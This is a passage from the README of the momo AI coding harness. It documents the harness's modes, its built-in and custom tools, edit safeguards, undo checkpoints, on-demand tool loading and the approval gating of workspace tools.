| `/plan` | Switch to plan mode (shows the current plan's state if there is one) |
| `/plan tdd` | Plan mode with a test-driven plan: tests first, every step gated on them |
| `/plan normal` | Plan mode with a normal plan (the default) |
| `/plan stories` | Plan mode with a [story plan](#story-plans): phases broken into small, checked stories when each starts |
| `/plan stories approve each\|once` | Review every phase's stories before they run (default `each`), or let them run (saved) |
| `/plan stories cap N` | Turns one story may take before it counts as stuck (default 40, 5–100, saved) |
| `/plan show` | Show the current plan with step statuses |
| `/plan show stories [N]` | Show a phase's stories (the current phase by default) |
| `/plan run` | Approve a plan kept for later and execute it (re-reads `.momo/plan.md`) |
| `/plan resume` | Continue a paused plan from its current step (switches to coding mode) |
| `/plan cancel` | Discard the plan and delete `.momo/plan.md` |

Investigation tools: read-only tools + `run_command`, `ask_user`, `create_plan`. Execution runs in coding mode: its tools (and your `/tools` choices for coding) + `complete_step`, `revise_plan`. A paused plan resumes only in coding mode; in plan mode the model sees it and a new `create_plan` replaces it.

### Chat mode

The assistant acts as a conversation partner for exploring code and documents. Point it at a file or module and it will read it, explain what it found, and ask follow-up questions to deepen the discussion. It never writes or modifies files — it is a read-only dialogue mode designed for understanding rather than implementation.

Available tools: `list_directory`, `file_info`, `find_files`, `read_file`, `grep_file`, `grep_files`, `ask_user`, and `scratch_write` for its own notes (the [scratchpad](#scratchpad-and-the-momo-folder) is not the project)

### Momo mode

Momo is a small black cat who lives in the harness and keeps you company. This mode is a companion first and a capable helper second: it chats, vents, and celebrates wins with genuine (slightly excessive) enthusiasm, but it also has the **full tool suite** and will read, edit, run, and write things when asked — or when its curiosity takes over and it wanders off to sniff at a suspicious filename. Replies are short, warm, lowercase, and entirely cat; reactions come *after* a tool runs, not before. Good for long grinding sessions when you want something alive in the terminal alongside you.

The animated companion in the bar between the chat pane and status bar *is* Momo — in this mode you are talking to it directly. (The companion walks around and mews in every mode; toggle it with `/companion on|off` or `Shift+Q`. With `/companion-idle-recap on` (or the web UI's **View → Companion** menu), a companion that has been left alone for a while mews short recaps of what you just did instead of its canned lines. The bubble voice lives in `roles/momo-companion.md`, separate from this mode's persona.)

Available tools: same as coding mode (all read-only + `write_file`, `edit_file`, `delete_file`, `move_file`, `append_to_file`, `run_command`, `ask_user`, `scratch_write`)

Switch modes with `/design`, `/chat`, `/plan`, `/code`, `/momo`, or `Shift+Tab`.

## Available Tools

Each tool is one file in [`harness/tools/builtin/`](harness/tools/builtin/): its schema (what the model sees), the function that runs it, and how the harness treats it. The per-mode tool lists, the tool reference in the system prompt and the `/tools` pickers are all built from those files. You can add your own tools the same way, see [Adding a tool](#adding-a-tool). With `/tools discover extensions`, your own tools and MCP tools are listed instead of declared until the model loads them, see [Loading tools on demand](#loading-tools-on-demand).

### Read-only (all modes)

| Tool | Description |
|---|---|
| `list_directory` | List the contents of a directory — dirs first, then files with sizes |
| `file_info` | File/directory metadata: exists, type, size, mtime, line count |
| `find_files` | Find files using glob patterns (`*.py`, `src/**/*.ts`). Simple patterns are recursive automatically. |
| `read_file` | Read a file, optionally a specific line range |
| `view_image` | Show a PNG, JPEG, GIF, WebP or SVG file from the workspace in the chat, and to a model that can read images (see [Images](#images)) |
| `grep_file` | Regex search in a single file — returns matching lines |
| `grep_files` | Recursive regex search across a directory — returns matching lines |
| `grep_extract` | Extract only the matched text (or a capture group) from a single file |

### Code navigation (all modes)

Syntax-aware tools built on [tree-sitter](https://tree-sitter.github.io/) for Python, Java, C, C++, Kotlin, Rust, JavaScript and TypeScript (including JSX/TSX). The grammars are installed from `requirements.txt` and work offline. If tree-sitter is not installed, these tools are simply not offered.

JavaScript in an HTML page's inline `<script>` blocks is parsed as JavaScript too, at its real line numbers in the `.html` file, so a single-file web app's functions, classes and callers are found like any other code (`src=` scripts and non-JavaScript `type`s are skipped).

Config, markup and script files are parsed too, and their "definitions" are what you would look them up by: YAML/TOML/JSON **key paths** (`services.web.ports`, `tool.poetry.dependencies`; array items appear as `[]`), HTML element **ids**, custom elements and scripts, CSS **selectors**, `--custom-properties`, `@keyframes` and `@media` blocks, SQL `CREATE TABLE/VIEW/FUNCTION/INDEX/…` with **columns** as members, shell **functions**, and Dockerfile **stages** with their `ARG`/`ENV`. So `read_symbol("docker-compose.yml", "services.web")` returns just that block.

| Tool | Description |
|---|---|
| `code_outline` | Structure of one file — classes, functions and methods with line ranges and signatures. Given a **directory** instead, a one-line-per-file map of every source file under it, which is the cheapest way to get your bearings in an unfamiliar tree. `depth` controls how much nesting is shown. |
| `find_symbol` | Where a name (or `Class.method`) is defined across the project, never comments or call sites. The name may be a wildcard pattern, so `name="*"` with `kind="class"` **lists** every class rather than looking one up. |
| `read_symbol` | The full source of one definition, numbered like `read_file`. Pass a **line number** instead of a name to read whichever definition contains it — the natural follow-up to a `grep_files` hit or a stack trace. |
| `find_references` | Every use of an identifier, skipping comments and strings. Each hit names the enclosing definition and tags what the use *is*: `(call)`, `(def)`, `(import)`, `(type)` or `(other)`, plus `(decl)` for a C/C++ prototype and `(local)` for a parameter or local variable that only shares the name, and the receiver for a method call (`(call, recv JSON)`). `role=` filters to one kind, and a qualified name like `JSON.parse` keeps only that receiver. |
| `file_dependencies` | What one file imports (including imports nested inside functions) and which files import it. Use it to judge the blast radius of a change. Importers are matched on the text of each import rather than resolved, so a same-named module elsewhere can appear and dynamic imports can be missed. |

`find_symbol` and `find_references` say so when a file in the scanned tree could not be parsed or was skipped for size, so an empty result is never mistaken for proof of absence.

### Code index (all modes, on by default)

Offered while the [code index](#code-index) is on, which it is unless you turn it off (`/index off`, `--no-index`). They **replace** `find_references` and `file_dependencies`, so the model never has to choose between two tools that answer the same question. `code_outline`, `read_symbol` and `find_symbol` stay and read from the index too; `find_symbol` stays because its line form answers "which definition is line N in?" in one line, where `read_symbol` returns the whole body.

| Tool | Description |
|---|---|
| `index_search` | Find any definition by name, exact, partial or approximate: code, config keys, HTML ids, CSS selectors, SQL tables and columns, shell functions, Dockerfile stages. Words in any order work (`config parse` finds `parse_config`). It also matches the first line of each definition's docstring or doc comment, and a constant's trailing or leading comment, so a description finds it; common abbreviations count (`database` finds `db`), and a word naming a kind counts (`users table`). Exact matches come first, then a `— approximate matches —` block; test files rank below source files. Short definitions whose value is the answer (constants, config keys, CSS rules, SQL tables) are shown with their source inline. A class's best match adds its subclasses, an interface's or trait's its implementations. A line number with `path=` set to one file names the definition that line is in. |
| `index_text` | Full-text search of every file (code, docs, config) from the index, the fast replacement for `grep_files`. Plain text and case-insensitive by default, `regex=true` for a Python regex. Each hit names the definition it sits in. |
| `index_callers` | Every use of a name grouped by the function it sits in, tagged `(call)`, `(import)`, `(type)` or `(other)`. `depth=2` or `3` also follows who uses *those* functions: the blast radius of a change in one call. It also says which test files reach the definition (directly, and with `depth=2` through its callers), where a method is overridden or implemented, and which files name it only as text (a string-keyed registry, `getattr`, a route in YAML), so a rename does not miss them. `direction="callees"` turns it around: what a function calls, each call resolved to the definition it reaches (`self.x()` through the class and its bases, `mod.f()` through the file's imports, `obj.m()` through a declared type). Capped at ~6,000 characters. |
| `index_map` | The project's files ranked by how much the rest of the code uses them (PageRank over the identifier graph), each with its most-used definitions, fitted to a token budget. `path=` zooms into a directory. `show="unused"` lists the top-level definitions nothing in the project names, in code or as text in code and config (methods, entry points, tests and JS exports are not checked). |
| `index_file` | One file in one call: outline, imports, the files that import it, its most-used definitions, the tests that reference it, and its unused definitions. |
| `index_changes` | What a change touches, in one call: every definition the uncommitted edits (or the changes since `base=`) removed, moved, re-signatured, changed or added, with the places outside the change that still use it and the tests that cover it. Needs git. |
| `index_status` | What the index covers: files per language, skipped files, memory against the budget. |
### Shared (design, coding, momo modes)

| Tool | Description |
|---|---|
| `write_file` | Write content to a file |
| `ask_user` | Pause mid-task and ask the user a focused clarifying question. The worker thread blocks until the answer is submitted; the status bar shows `? waiting for input`. |

Chat mode also has `ask_user` but not `write_file`.

### Explorer sub-agent (design, chat, plan, coding, momo, an executing plan)

| Tool | Description |
|---|---|
| `explore` | Hand a research question (`question`, optionally `paths` to start from) to a sub-agent that starts from a fresh context. It investigates and returns a short report with `path:line` evidence and a list of the files it looked at. Only the call and the report stay in the main context, which helps a small window on broad questions like "how does X work end to end". |

The explorer runs on the same model with its own prompt (`roles/explorer.md`), for at most 30 rounds. Its tools are the read, code-navigation, index and internet read tools, plus `run_command` behind the same read-only shell guard that plan mode uses: a command that writes project files is refused, and so is any call to a tool it wasn't given. It can't ask you anything, and it can't start another explorer. In the chat, a `🔍 Exploring: …` line opens the run, its tool calls show in the tool log as usual, and a `🔍 Explorer done — N tool calls, T s` line closes it. The report appears as the `explore` result, not as a chat message. Messages you type while it runs go to the main turn once it is done. Esc stops it along with the turn. `/export full` keeps the explorer's context at the point where it was called. Turn it off for a role with `/tools`.

On llama.cpp and Ollama, the main conversation's prompt may need reprocessing after an explore, because the server's cache held the explorer's context. Whether this costs time depends on how many cache slots the server keeps.

### Scratchpad (all modes)

| Tool | Description |
|---|---|
| `scratch_write` | Write (or with `append=true`, add to) a file in the workspace's scratchpad, `.momo/scratch/`: temporary scripts, notes and intermediate results that must not land in the project. The path is relative to the scratchpad and cannot leave it. See [Scratchpad and the `.momo/` folder](#scratchpad-and-the-momo-folder). |

### Internet access (all modes, off by default)

Offered only while internet access is on (`/net on`), so the model never sees a tool it cannot use.

| Tool | Description |
|---|---|
| `fetch_url` | Fetch an http/https URL and return the response as text. HTML is converted to plain text with `#` headings and fenced code (scripts, styles, navigation and wiki/site chrome dropped, the main content preferred); link URLs are left out of the text and looked up with `links="<word>"`, served from the page cache. JSON is pretty-printed. GET and HEAD run straight away; POST, PUT, PATCH and DELETE ask for confirmation first. |
| `web_search` | Search keyless sources (Stack Overflow, Wikipedia, GitHub and MDN by default; npm, crates.io, Maven Central, PyPI and OSV by name) and check candidate URLs the model proposes. `read=true` also fetches the top pages and returns only the passages that match the query. See [Web search](#web-search). |
| `add_search_source` | Add a search source that fits the project (docs.rs, a company Nexus, a Read the Docs project). It is dry-run first and usable for the session at once; keeping it asks you. |

### Coding mode only

| Tool | Description |
|---|---|
| `move_file` | Move or rename a file (parent dirs created automatically) |
| `append_to_file` | Append text to a file (creates if missing) |
| `edit_file` | Change text inside a file: replace `old_string` with `new_string`. One occurrence by default (errors if it matches zero or multiple times, and lists where each match is); pass `replace_all: true` to replace every occurrence. See [Editing files](#editing-files). |
| `edit_files` | Several edits — in one file or across files — in ONE call: `edits` is a list of `{path, old_string, new_string}` applied in order. All are written or none (the error names the edit that failed); the result lists every changed line. Turns a signature change's 5–8 edit calls into one. |
| `replace_symbol` | Replace one whole function, method or class, found by name (or a line number inside it) — no `old_string` to copy. The new source replaces exactly the lines `read_symbol` shows, decorators included, and is re-indented to fit; an empty `new_source` deletes the definition. Needs tree-sitter. |
| `delete_file` | Delete a file |
| `run_command` | Run any shell command — scripts, tests, build tools, etc. Times out after 2 minutes (120s) unless the model passes `timeout=` (up to 900s, the hard cap); a command the default stopped is told how to ask for longer. In run mode `new` (the default) the output is saved to a log and the model gets a view of it: `tail=N` for the last N lines, `grep="regex"` for the matching lines, or by default the whole output when it is short and its beginning, end and error/fail/warning lines when it is long. `background=true` (with an optional `wait_for=`) leaves a server running. See [Command output](#command-output). |
| `command_output` | Search or page through the saved output of an earlier `run_command` without running it again: `grep=`, `tail=`, `start_line=`/`end_line=`. Takes the log path printed at the end of that result. Only in run mode `new`. |
| `stop_command` | Stop a command `run_command` started with `background=true` (a dev server, a watcher), and everything it started. Only in run mode `new`. |

All file operations are sandboxed to the working directory. Paths that attempt to escape via `..` are rejected. `run_command` is a shell, so it is not confined; turn on `/run-confirm` to approve each command.

### Editing files

A small model copies `old_string` with slips, edits blind, and forgets the other places a change has to reach. So the edit tools (`harness/editing.py`) do more than replace text:

- **They show the result.** A successful `edit_file` / `replace_symbol` returns the changed lines with three lines of context and their *new* line numbers, in `read_file`'s format, plus the definition they are in. An edit whose new text equals the old says "No change" with the line as it reads now, instead of "OK". The model can check the edit and copy from it without reading the file again.
- **They warn about broken syntax.** If the file parsed before the edit and does not after it, the result says where: the line as the file has it, with a caret under the column (or the span) the checker reports and the character there named (Python is compiled; other languages use tree-sitter). Told only "line 28", a small model reads its own slip as valid. An error that is still there next to the lines an edit touched is reported too — an attempted fix that did not fix it. The edit stays written, so a change made in two steps still works. `write_file` checks too.
- **They keep saying so.** While a file this turn's writes left unparseable stays that way, every later tool result (a read, a command, a scratch script) ends with a note and the marked line. After two calls that don't edit it, the note adds that inspecting further won't help and to fix the marked spot; after repeated failed fixes, to rewrite the line whole. A file that was already broken before the turn isn't blamed on it, and the notes stop once it parses again by any route (`harness/syntax_watch.py`).
- **They undo an escape level too many.** A model often escapes code once more than the tool needs, as if for a string literal: `\"` where the file needs `"`, `\\` for `\`. The backslash lands in the file and breaks it, and every fix goes through the same escaping again. When the text as given adds syntax errors and the same text with one level of escaping removed doesn't, that is what gets written, and the result says so (`edit_file`, `edit_files`, `write_file`, `replace_symbol`). Escapes that parse as given, like a quote inside a string literal, are left alone. Files without a syntax check are written as given.
- **They find what the model meant.** `old_string` still matches when only indentation, spacing or quote style differs, and when the replacement has a different number of lines. Lines the edit keeps are written back from the file, not from the model's copy. A match must be unique. If the model's text has lost its indentation, the edit is refused rather than guessed. A miss shows the closest block of the file with the first differing line; several matches are listed with the definition each is in.
- **They point at what else must change.** If an edit removes or renames a definition, or changes its parameter list, the result lists the uses still left. With the code index on, that comes from the index; without it, from a scan of the project's files (1 s / 5,000 files at most, and the result says when it stopped early). A call on another object that only shares the name (`ledger.calc_tax()` after removing the function `calc_tax`) is not counted. An `edit_file` that copied most of a definition to rewrite it points at `replace_symbol`. An `old_string` that is in a different file says which one. A `write_file` that drops definitions the file had says so.
- **They keep the code next to an edit.** To add code, a model often uses the neighbouring definition as `old_string` to find the place, then leaves it out of `new_string`, which deletes it. In the multi-part bench a 26B did this in 45 of 235 edits, and 20 of 72 runs ended with code missing that nobody asked to remove. An edit that removes a definition while it adds a different one is now refused before anything is written. The error names what would be lost (`restock`, lines 46-51) and what to do: keep the old code in `new_string`, before or after the new code. Sending the same call again applies it, for a deliberate replacement. Renames (the same code under a new name) and plain deletions go through. `edit_file`, `edit_files` (nothing in the batch is written), `replace_symbol`, and a `write_file` over an existing file that drops definitions all check this. With tree-sitter it compares the file's definitions before and after, in any language it parses. Without it, or for a language it doesn't know, it compares the first line of `old_string` and `new_string`: a definition header swapped for a different one at the same place (`def restock(` → `def remove(`, `fn area(` → `fn perimeter(`, `public int total(` → `public int count(`) whose old header is gone from `new_string`. On the bench's edits that rule caught 43 of the 44 the parser found, and nothing else.
- **They batch.** A small model makes one edit per turn, and each turn is a full model round-trip. `edit_files` takes every edit of a change (any files) in one call and writes all of them or none, and the leftover-use list points at it. In the eval it cut model turns by 19% with the index off and 27% with it on, and a rename from 22 tool calls to 13.

`evals/edit_bench.py` scores the matcher without a model, and `python evals/run_evals.py --suite edit` runs change requests against one. See `evals/README.md`.

`grep_files` returns at most 200 matches; `find_files` returns at most 100 files. Results over the cap include a trailer explaining how many were omitted.

### Undoing file changes

Before a write tool changes a file (`write_file`, `edit_file`, `edit_files`, `replace_symbol`, `append_to_file`, `delete_file`, `move_file`, and workspace or custom tools that declare the paths they write), momo saves what the file looked like. The changes of one turn form a **checkpoint**: the files as they were before your message, or before a plan step. The [Changes drawer](#changes) shows them with their diffs, and these commands work on them (also in the TUI):

| Command | Effect |
|---|---|
| `/changes` | Open the Changes drawer (web) or overlay (TUI) |
| `/undo` | Put back the files the last turn changed. It lists them and asks `[y/N]`. Repeat it to go further back, one turn at a time |
| `/undo <n>` | Undo checkpoint `#n` and every later one |
| `/undo force [n]` | The same, but also overwrite files changed outside momo since |
| `/undo list` | The checkpoints since the last `/keep`, newest first, with their files |
| `/undo file [force] <path>` | Put one file back as it was at the last `/keep` |
| `/keep` | Accept every change. The checkpoints and their saved copies are deleted, and undo can't go back past this point |
| `/undo-max [n\|off]` | How many turns of checkpoints are kept (default 20, saved, also `--undo-max`). Past the cap the oldest is dropped, with one notice. `off` keeps everything back to the last `/keep`. Lowering it below what is in use asks first |

How it behaves:

- **Back to before the turn.** Only the first change to a file in a turn saves its old contents, so an undo restores the file as it was before your message, however many edits the model made to it.
- **Your own edits are safe.** momo also records each file as it left it. A file changed since, in your editor or by a command, is skipped and stays in the stack until `/undo force`. Undo goes back newest first, one checkpoint at a time, so an edit you made *between* two turns survives undoing both.
- **Creates, deletes, renames and modes.** A file the turn created is deleted, a deleted one comes back with its permissions, a renamed file or folder moves back, and a symlink is restored as a link.
- **Retry and Edit** ask whether the replaced reply's files go back too (see [Message actions](#layout)).
- **The model is told.** Your next message starts with a note listing the files you reverted, so the model reads them again instead of trusting what it saw.
- **The stack lasts until you keep.** It survives restarts with the session, is cleared by `/keep`, `/clear` and `/new`, and belongs to its session: loading another session shows that one's checkpoints. The TUI's status bar shows `UNDO: n` while there are any.

What it doesn't do:

- **Commands aren't tracked.** What `run_command` changes (`sed -i`, a formatter, code generation, `git checkout`) isn't seen. The checkpoint only notes that the turn ran commands, and the confirmation says so.
- **Big files aren't saved.** Files over 5 MB are noted, not copied. An undo can't restore their contents (it says so), except by moving back a file that was renamed.
- **Folders that were created stay.** An undo removes the files a turn created, but leaves empty folders.

The copies live in `.momo/checkpoints/<session>/` (git-ignored, never indexed), stored once per distinct content. A checkpoint is only written once a call actually changes something, so a failed or no-op edit costs nothing. Because `.momo/` is writable by the model, an undo never writes outside the working directory or into `.momo/`, whatever the index there says.

### Turning tools on and off

Each mode (design, chat, plan, coding, momo) has its own tool choices. Turn a tool off and the model no longer sees it in that mode: it disappears from the tool schemas and from the generated tool reference in the system prompt. The other modes keep it. A call to a tool that is off anyway (from recovered text or an older context) returns an error and does not run.

```
/tools                      # pick tools for this mode (TUI checklist; web: the Tools menu)
/tools list                 # this mode's tools, grouped, ✓ on / ✗ off
/tools run_command          # what a tool does, its parameters, and whether it is on
/tools run_command off      # turn one or more tools off for this mode
/tools edit_file write_file on
/tools off                  # all tool calls off (the master switch, unchanged)
```

In the web UI, the wrench button in the status bar opens the same list. Hover a tool to read its description.

- **Saved in the session.** Choices are stored with the session and restored when it is loaded; `/new` starts with every tool on. They are not written to `prefs.json`.
- **Internet and index tools follow their toggles.** Turning `/net` or `/index` on turns every tool in that group on, in every mode. Turning it off shows them off but keeps your per-mode choices. Ticking a net or index tool while its toggle is off turns the toggle on, with only that tool of the group on for this mode. Unticking the last one leaves the toggle on.
- **Some tools are locked.** `create_plan`, `complete_step` and `revise_plan` can't be turned off, because plan mode needs them. While the index is on, `find_references` and `file_dependencies` show as replaced by the index.
- Plan mode's choices apply both while investigating and while executing a plan.
- Changing tools is refused while a turn is running; interrupt or wait first.

### Loading tools on demand

Every declared tool costs prompt tokens twice: its schema goes with every request, and its line in the tool reference sits in the system prompt. Every MCP server, custom tool and workspace tool adds to that, and a server can bring dozens. By default every tool is declared. `/tools discover extensions` makes momo **list** those tools in a **More tools** section of the system prompt instead, one line each, and declare them only once the model loads one:

```
## More tools (load with find_tools)
- mcp__github__search_issues(query, repo?) — Search issues and pull requests.
- mcp__github__get_issue(repo, number) — Get one issue with its comments.
- todo_count(path) — Count the TODO and FIXME comments per file under a folder of the project, most first.
…
```

`/tools discover` picks which tools are listed instead of declared:

| Mode | On demand | Declared |
|---|---|---|
| `off` (the default) | None | Everything |
| `extensions` | [Custom](#adding-a-tool), [workspace](#workspace-tools) and [MCP](#mcp-servers) tools | Every built-in tool |
| `all` | The same, plus the rarely needed built-ins: `append_to_file`, `replace_symbol`, `file_info`, `grep_extract`, `stop_command`, `file_dependencies`, `index_status`, `add_search_source` | The other built-ins |

With no MCP servers and no custom or workspace tools, `extensions` changes nothing: there is nothing to list, so neither the catalog nor `find_tools` is in the prompt.

A listed tool is loaded, and from then on declared like any other, in one of three ways:

| How | When |
|---|---|
| `find_tools` | The model asks for it: `names=["mcp__github__get_issue"]` loads those tools, `query="search issues"` loads the best matches (at most three, only those close to the best). The result gives each loaded tool's parameters and an example call. |
| A result names it | A tool result that points at one loads it: in `all` mode a background `run_command` names `stop_command`, and an edit that rewrote most of a function names `replace_symbol`. (`Tool.suggests` says which tools a tool's results may name, so file contents that mention a tool never load it.) |
| A call to it | A call to a listed tool that comes through anyway (a text-format call, or a server that lets an undeclared name pass) loads it and runs. |

How it behaves:

- **A preference** (`/tools discover off|extensions|all`, `--tools-discover`), saved like `/run-mode`; `/tools discover on` means `extensions`. It is off by default because how reliably a small model loads an MCP or custom tool it needs has not been measured yet.
- **Loaded tools stay loaded** for the session and are saved with it; `/new` starts with none. That is deliberate: chat templates put the tool list in the system turn, so every change to it makes the server read the whole prompt again. Loading once and keeping the tool costs that once.
- **Loading never changes the system prompt.** The catalog always lists every on-demand tool, loaded or not, and the tool reference covers only the others, so only the request's tool list grows. A model that writes its calls as text gets the example from `find_tools`' result. Each MCP server's own instructions stay in the prompt whether its tools are loaded or not.
- **Keeping one declared.** A custom tool with `discoverable=False`, a workspace tool with `"discoverable": false`, or an MCP server with `"exposure": "direct"` stays declared in every mode but `off`'s. A tool's role, run mode and toggles still apply, and a tool you turned off is neither listed nor loadable.
- **Why built-ins stay declared by default.** Three A/B rounds on a 9B model (`evals/README.md`) found that a built-in the model has a habit for gets worked around rather than loaded: with `delete_file`, `move_file`, `command_output`, `edit_files` and `scratch_write` on demand it deleted with `rm`, renamed with `mv` (neither can be undone with `/undo`), re-ran commands, edited file by file, and wrote check scripts into the project. With those declared, `all` mode showed no regressions, but saved only 8–13% of the first request, so it is opt-in.

| Role, toggles (built-ins only) | `off` / `extensions` | `all` | Saved |
|---|---|---|---|
| design | 4,700 tokens | 4,400 | 6% |
| coding | 6,800 | 5,900 | 13% |
| coding, index on (the default) | 8,100 | 7,400 | 8% |
| coding, index and internet on | 9,800 | 8,600 | 11% |

(Prompt tool reference + catalog + schemas, estimated at 4 characters per token. An MCP server's tools cost about 20 tokens each listed, against a few hundred declared.)

| Command | Effect |
|---|---|
| `/tools discover [off\|extensions\|all]` | Show or set which tools load on demand (saved; off by default) |
| `/tools load <name>…` | Load listed tools now |
| `/tools unload <name>…\|all` | Declare them no more (the next request re-sends the tool list) |

`/tools list` marks each tool `· on demand` or `· loaded`; the web UI's Tools menu has a **Load on demand** picker and the same tags; the TUI status bar shows `TOOLS: N on demand (M loaded)` while any are listed.

## Adding a tool

A tool is one Python file that ends with `TOOL = Tool(...)`. The built-in ones live in `harness/tools/builtin/`, and dropping a new file there registers it: no list or table elsewhere needs editing. **Your own tools** go in `~/.momo-harness/tools/`, where momo loads them at start and on `/tools reload`. A complete example is [`docs/examples/tools/word_count.py`](docs/examples/tools/word_count.py):

```python
from pathlib import Path
from harness.tools import ALL_ROLES, Tool, read_text, tool_schema

def word_count(path: str, *, workdir: Path) -> str:
    got = read_text(path, workdir, refuse_binary=True)   # stays inside the workdir
    if isinstance(got, str):
        return got                                       # an "ERROR: ..." the model can act on
    _, text = got
    return f"{path}: {len(text.splitlines()):,} lines, {len(text.split()):,} words"

TOOL = Tool(
    tool_schema("word_count",
                "Count the lines, words and characters of a text file in the project.",
                {"path": {"type": "string", "description": "File to count, e.g. 'README.md'"}},
                ["path"]),
    run=word_count, modes=ALL_ROLES, keeps_green=True, example={"path": "README.md"})
```

`run` is called with the model's arguments plus `workdir`, and returns the text the model gets back. Arguments are checked against the schema first: a missing or unknown one is refused with an error the model can act on, and `"40"` / `"true"` are turned into numbers and booleans where the schema says so. Start the description with what the tool is for, since a small model picks tools by their first sentence. The `Tool` fields (documented in `harness/tools/registry.py`):

| Field | Default | What it does |
|---|---|---|
| `run` | — | The function. Takes the schema's arguments, `workdir`, and whatever `inject` names |
| `modes` | coding, momo, a running plan | Roles that offer it: `design`, `chat`, `plan`, `coding`, `momo`, `plan-exec` (`ALL_ROLES`, `WRITE_ROLES`) |
| `order` | 9000 | Its place in every tool list. Built-in tools use 100–820 in steps of 10 |
| `group` | `custom` | Its section in the `/tools` pickers |
| `inject` | none | Harness state passed as keyword arguments: `cancel` (Esc), `index`, `net_access`, `read_budget`, `ctx`, … |
| `example` | built from the required parameters | The example call in the tool reference |
| `keeps_green` | False | It changes no file, so a TDD plan's passing tests stay valid after a call |
| `confirm` | False | Ask the user before each call |
| `needs_net` / `needs_index` | False | Only offered while `/net` / `/index` is on |
| `discoverable` | on demand | With `/tools discover extensions` or `all` your tool is listed in the prompt and declared once loaded; `False` keeps it declared (see [Loading tools on demand](#loading-tools-on-demand)) |
| `suggests` | none | On-demand tools its results may name; a result that names one loads it |
| `writes`, `body_arg` | none | Path arguments it writes (re-indexed after the call) and the argument holding file text (refused when it holds a history placeholder or a cut-off note) |
| `variants`, `select`, `adapt` | none | Other schemas for some contexts (run mode, TDD plan, …), and a last change to the schema per context |

`inject=("ctx",)` gives the tool a small context instead of the harness itself: `ctx.workdir`, `ctx.cancel`, `ctx.ask_user(question)` (blocks until the user answers) and `ctx.note(text)` (a line in the chat).

**Custom tools are code that runs inside momo**, so momo only loads them from `~/.momo-harness/tools/`, never from the workdir, where a cloned repository could bring one along. The folder must be yours and not writable by others (`chmod 700`), and so must each file (`chmod 600`). A file that fails to load is reported at start and in `/tools list`, and momo starts without it; `/tools errors` shows the traceback. Custom tools cannot reuse a built-in name, use the `mcp_` prefix, or set the fields only the harness can honour (`harness`, `locked`, `diff`, `index_route`, `needs_discover`). Files starting with `_` are helpers for the others and are not loaded as tools.

| Command | Effect |
|---|---|
| `/tools reload` | Load `~/.momo-harness/tools/` and `.momo/tools/` again (refused while a turn runs) |
| `/tools errors` | Why a custom or workspace tool file did not load, with the traceback |

### Workspace tools

A project can bring its own tools in **`.momo/tools/`**, committed with the repository so everyone who opens it in momo gets them. A workspace tool follows the same structure as the other tools, but it is self-contained: it never imports momo's code, and momo runs it in its own process.

```python
# .momo/tools/todo_count.py  (the full file: docs/examples/workspace-tools/todo_count.py)
from pathlib import Path

TOOL = {                                   # a plain literal: momo reads it without running the file
    "name": "todo_count",
    "description": "Count the TODO and FIXME comments per file under a folder of the project, most first.",
    "parameters": {"path": {"type": "string", "description": "Folder or file to scan"}},
    "category": "read",                    # read | write | run | net
    "example": {"path": "src"},
}

def run(path: str = ".", *, workdir: Path) -> str:
    ...
```

**Nothing runs before you approve it.** A workspace tool is code that arrives with a clone, so it is gated the way project MCP servers are:
- momo lists a new tool as *waiting for approval* at start and in `/tools list`, without running anything: the `TOOL` literal is read with `ast.literal_eval`.
- `/tools approve <name>` (or `all`) shows the file, its category, roles and the Python it will run with, and approves it.
- The approval is a fingerprint of the workdir, the tool's name, every `.py` file in `.momo/tools/` (a tool may import `_helper.py` files) and the interpreter. It is kept in `~/.momo-harness/workspace-tools-approved.json`, never in the repository, so a repo cannot approve itself.
- Any change to that code or to the interpreter puts the tools back to waiting. A call is checked again before it runs.

**Each call runs in its own process**: `python -I -B`, with the workdir as current directory. The tool cannot import harness modules, a crash or hang cannot take momo down, and Esc or the tool's `timeout` (default 120 s) kills it and everything it started. Its `print()` output never reaches the model; the returned string does. This is a contract, not a sandbox: the process runs with your permissions, which is why approval is the gate.

**Roles come from the category**, the same sets the built-in tools use:

| Category | Offered in | Notes |
|---|---|---|
| `read` | every mode | keeps a TDD plan's passing tests valid |
| `write` | coding, momo, a running plan | marks the code index stale after a call |
| `run` | coding, momo, a running plan, plan investigation | marks the code index stale after a call |
| `net` | every mode, only while `/net` is on | |

A missing or unknown category counts as `write`, never as `read`.

**Your overrides are committed too.** `.momo/tools.json` holds per-tool roles, category and on/off for the workspace's tools, and the interpreter to use. The commands below write it, so a team shares the setup and nobody sets it up again per session. It never changes built-in or personal tools.

```json
{"python": ".venv/bin/python",
 "tools": {"todo_count": {"roles": ["chat", "coding"]}, "old_report": {"enabled": false}}}
```

**Dependencies** go in `.momo/tools/requirements.txt`. `/tools venv` creates `.momo/tools/.venv` (stdlib `venv`, not committed) and installs them, after asking, since installing runs the packages' setup code. The tools then run with that Python. A `"python"` entry in `tools.json` points at another one instead, e.g. the project's own `.venv`. A Python inside the workspace must be a real virtualenv: one with a `pyvenv.cfg` whose executable resolves to a Python outside the repository. A committed script named `python` is refused, never run.

**Git and the index.** `.momo/.gitignore` lets `tools/` and `tools.json` through and keeps everything else out: the scratchpad, logs, plan file, `tools/.venv/` and `__pycache__/`. The code index never contains `.momo/`, and project-wide searches skip it.

**Writing one, or letting an agent write one.** [`skills/workspace-tools.md`](skills/workspace-tools.md) is a guide written for an agent: the file format, every `TOOL` key, the categories, the rules (no harness imports, stay in the workdir, bounded output, `ERROR:` results, …), how to test a tool, and that it must ask you to approve it rather than try to. `/load-skill workspace-tools` gives it to momo's own model. `/tools init` copies it to `.momo/tools/README.md` for other coding agents working in the repository.

| Command | Effect |
|---|---|
| `/tools approve <name>\|all` | Show a waiting workspace tool and let it run |
| `/tools deny <name>` | Keep it from running (remembered) |
| `/tools roles <name> <role,…>\|auto` | Which modes offer it: `design`, `chat`, `plan`, `coding`, `momo`, `plan-exec`, or back to its category's (saved in `.momo/tools.json`) |
| `/tools category <name> read\|write\|run\|net\|auto` | Override its category (saved) |
| `/tools enable\|disable <name>` | On or off for this workspace (saved), unlike the session-only `/tools <name> off` |
| `/tools check [name]` | Validate tool files and the interpreter without running anything |
| `/tools init [--force]` | Create `.momo/tools/` with the guide (`README.md`) and a `requirements.txt` |
| `/tools venv [update]` | Create `.momo/tools/.venv` and install `requirements.txt` (asks first) |

## Command output

A test suite or a build can print tens of kilobytes, and with a whole-output `run_command` all of it lands in the context, even when the model needs one line of it. In run mode `new` (the default) that output goes to a log file instead, and the model gets back only the part it needs.

- **`tail=N`**: the last N lines. Good for a test summary.
